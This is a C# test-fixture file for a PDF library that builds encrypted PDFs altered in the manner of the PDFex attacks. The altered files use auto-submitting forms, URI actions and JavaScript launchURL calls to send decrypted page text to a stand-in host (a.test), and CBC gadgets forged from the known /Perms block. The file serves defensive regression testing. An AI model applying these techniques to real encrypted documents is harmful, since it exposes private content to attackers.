using System.Security.Cryptography;
using System.Text;
using Excise.Objects.Encryption;

namespace Excise.TestSupport;

/// <summary>
/// Encrypted PDFs that were changed by someone without the password (#2706), after the 2019 PDFex research
/// (https://pdf-insecurity.org/encryption/encryption.html), and valid ones that encrypt strings, streams and
/// attachments in different ways (7.6.6). All open with <see cref="Password"/>.
/// </summary>
/// <remarks>
/// The gadgets use only what an attacker has: the encrypted bytes, and the /Perms entry, whose
/// plaintext is known. They are for AES-256, which uses one key for the whole file.
/// </remarks>
internal static class AlteredEncryptedFixtures
{
    public const string Password = "secret";

    /// <summary>The text an attacker is after. It is on the page, and so encrypted.</summary>
    public const string PageText = "Private page text";

    /// <summary>In the document title and in a comment, as strings.</summary>
    public const string TitleText = "Private title";

    /// <summary>
    /// 16 characters, one AES block, so there is no room for a name under .invalid. Names under .test are
    /// reserved too (RFC 6761).
    /// </summary>
    public const string GadgetAddress = "http://a.test/?q";

    /// <summary>The content of the attached file in <see cref="MixedMethods"/>.</summary>
    public const string AttachedText = "Private attachment";

    // ─── Direct exfiltration: readable parts added beside the encrypted ones ────

    /// <summary>Every altered file, with web addresses under <paramref name="web"/>.</summary>
    public static IEnumerable<(string Name, byte[] Bytes)> All(string web) =>
    [
        ("form-sends-the-text", FormSendsTheText(web)),
        ("link-holds-the-text", LinkHoldsTheText(web)),
        ("script-reads-the-text", ScriptReadsTheText(web)),
        ("gadget-in-a-form-address", GadgetInAnAddress(form: true)),
        ("gadget-in-a-link", GadgetInAnAddress(form: false)),
        ("gadget-in-a-half-open-object-stream", GadgetInAHalfOpenObjectStream()),
    ];

    /// <summary>A form that takes the encrypted page content as its value and submits itself on opening.</summary>
    private static byte[] FormSendsTheText(string web)
    {
        var file = new EncryptedPdf(strings: null);
        file.Pdf.Set(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 10 0 R /AcroForm << /Fields [11 0 R] /DR << /Font << /F1 6 0 R >> >> >> >>");
        file.Pdf.Set(3, RawPdf.Page("/Annots [11 0 R] /AA << /O 10 0 R >>"));
        file.Pdf.Set(10, $"<< /S /SubmitForm /F << /FS /URL /F ({web}/submit) >> /Flags 4 >>");
        file.Pdf.Set(11, "<< /Type /Annot /Subtype /Widget /FT /Tx /T (Stolen) /V 5 0 R /Rect [72 600 272 630] /P 3 0 R /DA (/F1 12 Tf 0 g) >>");
        return file.Build();
    }

    /// <summary>A base address for the whole document, and a link whose relative address is an encrypted string.</summary>
    private static byte[] LinkHoldsTheText(string web)
    {
        var file = new EncryptedPdf();
        file.Pdf.Set(1, $"<< /Type /Catalog /Pages 2 0 R /URI << /Base {file.String($"{web}/")} >> /OpenAction 10 0 R >>");
        file.Pdf.Set(3, Page("/A 10 0 R"));
        file.Pdf.Set(10, $"<< /S /URI /URI {file.String(TitleText)} >>");
        return file.Build();
    }

    private static byte[] ScriptReadsTheText(string web)
    {
        var file = new EncryptedPdf(strings: null);
        file.Pdf.Set(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 10 0 R /Names << /JavaScript << /Names [(Start) 10 0 R] >> "
            + "/EmbeddedFiles << /Names [(page) << /Type /Filespec /F (page) /EF << /F 5 0 R >> >>] >> >> >>");
        file.Pdf.Set(3, Page("/A 10 0 R"));
        file.Pdf.Set(10, $"<< /S /JavaScript /JS (app.launchURL\\(\"{web}/\" + util.stringFromStream\\(this.getDataObjectContents\\(\"page\"\\)\\)\\);) >>");
        return file.Build();
    }

    // ─── CBC gadgets: encrypted parts changed without the key ─────────────────

    /// <summary>An address that starts as the attacker chose and ends with the text of the page.</summary>
    private static byte[] GadgetInAnAddress(bool form)
    {
        var file = new EncryptedPdf();
        var address = Hex([.. file.Gadget(GadgetAddress), .. file.EncryptedContent]);
        file.Pdf.Set(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 10 0 R >>");
        file.Pdf.Set(3, Page("/A 10 0 R"));
        file.Pdf.Set(10, form
            ? $"<< /S /SubmitForm /F << /FS /URL /F {address} >> /Flags 4 >>"
            : $"<< /S /URI /URI {address} >>");
        return file.Build();
    }

    /// <summary>
    /// An object stream whose only object is a string that never ends: the attacker's address, then the
    /// text of the page. A link uses it as its address.
    /// </summary>
    private static byte[] GadgetInAHalfOpenObjectStream()
    {
        EncryptedPdf file;
        byte[] data;
        // The noise differs with every key. A parenthesis in it could end the string before the text.
        do
        {
            file = new EncryptedPdf();
            data = [.. file.Gadget("9 0             "), .. file.Gadget("(http://a.test/?"), .. file.EncryptedContent];
        }
        while (file.Decrypt(data).AsSpan(EncryptedPdf.GadgetPlainLength + 16, 16).IndexOfAny((byte)'(', (byte)')', (byte)'\\') >= 0);
        file.Pdf.Set(3, Page("/A << /S /URI /URI 9 0 R >>"));
        // Each gadget is one chosen block and two that decrypt to noise.
        file.Pdf.SetObjectStreamData(8, $"/Type /ObjStm /N 1 /First {EncryptedPdf.GadgetPlainLength}", data, 9);
        return file.Build();
    }

    private static string Page(string linkEntries) =>
        RawPdf.Page($"/Annots [<< /Type /Annot /Subtype /Link /Rect [72 600 272 630] {linkEntries} >>]");

    // ─── Different methods for different parts ────────────────────────────

    public static readonly string[] MixedNames =
        ["strings-not-encrypted", "streams-not-encrypted", "attachments-only", "strings-rc4-streams-aes"];

    /// <summary>
    /// A valid file with a page, a title, a comment and an attachment. With <paramref name="filterByReference"/>
    /// the attachment's /Filter and /DecodeParms are objects of their own.
    /// </summary>
    public static byte[] MixedMethods(string name, bool filterByReference = false)
    {
        var file = name switch
        {
            "strings-not-encrypted" => new EncryptedPdf(strings: null),
            "streams-not-encrypted" => new EncryptedPdf(streams: null, attachments: null),
            "attachments-only" => new EncryptedPdf(strings: null, streams: null),
            "strings-rc4-streams-aes" => new EncryptedPdf(strings: "V2", streams: "AESV2", attachments: "AESV2"),
            _ => throw new ArgumentOutOfRangeException(nameof(name), name, "no such file"),
        };
        file.Pdf.Set(1, $"<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles << /Names [{file.String("a.txt", 1)} 8 0 R] >> >> >>");
        file.Pdf.Set(3, RawPdf.Page("/Annots [10 0 R]"));
        file.SetAttachment(7, AttachedText, filterByReference);
        file.Pdf.Set(8, $"<< /Type /Filespec /F {file.String("a.txt", 8)} /UF {file.String("a.txt", 8)} /EF << /F 7 0 R >> >>");
        file.Pdf.Set(10, $"<< /Type /Annot /Subtype /Text /Rect [300 600 320 620] /Contents {file.String(TitleText, 10)} >>");
        file.Pdf.Set(12, $"<< /Title {file.String(TitleText, 12)} >>");
        file.Pdf.Trailer += " /Info 12 0 R";
        return file.Build();
    }

    /// <summary>Only the attachment is encrypted, and it is pinned to the page instead of the document.</summary>
    public static byte[] ProtectedAttachmentOnThePage()
    {
        var file = new EncryptedPdf(strings: null, streams: null);
        file.Pdf.Set(3, RawPdf.Page("/Annots [10 0 R]"));
        file.SetAttachment(7, AttachedText, filterByReference: false);
        file.Pdf.Set(8, "<< /Type /Filespec /F (a.txt) /UF (a.txt) /EF << /F 7 0 R >> >>");
        file.Pdf.Set(10, "<< /Type /Annot /Subtype /FileAttachment /Rect [300 600 320 620] /FS 8 0 R >>");
        return file.Build();
    }

    private static string Hex(byte[] data) => $"<{Convert.ToHexString(data)}>";

    /// <summary>
    /// A one-page file encrypted with <see cref="Password"/>. Each kind of data has a method: AESV3 (AES-256),
    /// AESV2, V2 (RC4), or null for none.
    /// </summary>
    private sealed class EncryptedPdf
    {
        public const int GadgetPlainLength = 32;

        private const long Permissions = -4;
        private static readonly byte[] FileId = Encoding.ASCII.GetBytes("excise-test-file");

        private readonly PdfStandardSecurityEncryptor _keys;
        private readonly string? _strings, _streams, _attachments;

        public EncryptedPdf(string? strings = "AESV3", string? streams = "AESV3", string? attachments = "AESV3")
        {
            (_strings, _streams, _attachments) = (strings, streams, attachments);
            var password = Encoding.ASCII.GetBytes(Password);
            var methods = new[] { strings, streams, attachments }.OfType<string>().Distinct().ToArray();
            var aes256 = methods.Contains("AESV3");
            _keys = aes256
                ? PdfStandardSecurityEncryptor.CreateR6(password, password, Permissions, encryptMetadata: true)
                : PdfStandardSecurityEncryptor.CreateR4(password, password, Permissions, encryptMetadata: true, FileId);
            EncryptedContent = Encrypt(streams, 5, RawPdf.Latin1(RawPdf.ShowText(PageText)));

            Pdf.SetStream(5, "", EncryptedContent);
            var filters = string.Join(' ', methods.Select(m => $"/{m}Filter << /CFM /{m} /AuthEvent /DocOpen /Length {(aes256 ? 32 : 16)} >>"));
            Pdf.Set(20, $"<< /Filter /Standard /V {(aes256 ? 5 : 4)} /R {(aes256 ? 6 : 4)} /Length {(aes256 ? 256 : 128)} /P {Permissions} "
                + $"/O {Hex(_keys.O)} /U {Hex(_keys.U)} "
                + (aes256 ? $"/OE {Hex(_keys.OE!)} /UE {Hex(_keys.UE!)} /Perms {Hex(_keys.Perms!)} " : "")
                + $"/CF << {filters} >> /StmF /{Filter(streams)} /StrF /{Filter(strings)} /EFF /{Filter(attachments)} >>");
            Pdf.Trailer = $"/Encrypt 20 0 R /ID [{Hex(FileId)} {Hex(FileId)}]";
        }

        public RawPdf Pdf { get; } = new();

        /// <summary>The page content as it is in the file.</summary>
        public byte[] EncryptedContent { get; }

        /// <summary>A string of object <paramref name="number"/>.</summary>
        public string String(string text, int number = 0) => Hex(Encrypt(_strings, number, RawPdf.Latin1(text)));

        public void SetAttachment(int number, string text, bool filterByReference)
        {
            var (filter, parameters) = ("[/Crypt]", $"[<< /Type /CryptFilterDecodeParms /Name /{Filter(_attachments)} >>]");
            if (filterByReference)
            {
                Pdf.Set(13, filter);
                Pdf.Set(14, parameters);
                (filter, parameters) = ("13 0 R", "14 0 R");
            }
            Pdf.SetStream(number,
                "/Type /EmbeddedFile" + (_attachments == _streams ? "" : $" /Filter {filter} /DecodeParms {parameters}"),
                Encrypt(_attachments, number, RawPdf.Latin1(text)));
        }

        /// <summary>
        /// Encrypted bytes that decrypt to <paramref name="block"/> and then noise. /Perms is one encrypted block
        /// with known plaintext; what stands before it is mixed into its decrypted value.
        /// </summary>
        public byte[] Gadget(string block)
        {
            var known = new byte[16];
            BitConverter.TryWriteBytes(known, (int)Permissions);
            known.AsSpan(4, 4).Fill(0xFF);
            "Tadb"u8.CopyTo(known.AsSpan(8));
            // The last four bytes are random. An attacker tries values; the test looks them up.
            using var aes = Aes.Create();
            aes.Key = _keys.FileKey;
#pragma warning disable CA5358 // /Perms is defined as AES-ECB (7.6.4.4.9)
            aes.DecryptEcb(_keys.Perms!, PaddingMode.None).AsSpan(12, 4).CopyTo(known.AsSpan(12));
#pragma warning restore CA5358
            var chosen = Encoding.ASCII.GetBytes(block);
            return [.. known.Zip(chosen, (a, b) => (byte)(a ^ b)), .. _keys.Perms!];
        }

        /// <summary>What a reader with the password gets from <paramref name="data"/>, whose first block is the start value.</summary>
        public byte[] Decrypt(byte[] data)
        {
            using var aes = Aes.Create();
            aes.Key = _keys.FileKey;
            return aes.DecryptCbc(data.AsSpan(16), data.AsSpan(0, 16), PaddingMode.None);
        }

        public byte[] Build() => Pdf.Build();

        private static string Filter(string? method) => method == null ? "Identity" : $"{method}Filter";

        private byte[] Encrypt(string? method, int number, byte[] data) => method switch
        {
            null => data,
            "AESV3" => _keys.EncryptBytes(data),
            "AESV2" => _keys.EncryptObjectBytes(number, 0, data),
            "V2" => Rc4.Transform(PdfStandardSecurityHandler.ComputeObjectKey(_keys.FileKey, number, 0, usesAes: false), data),
            _ => throw new ArgumentOutOfRangeException(nameof(method), method, "no such method"),
        };
    }
}
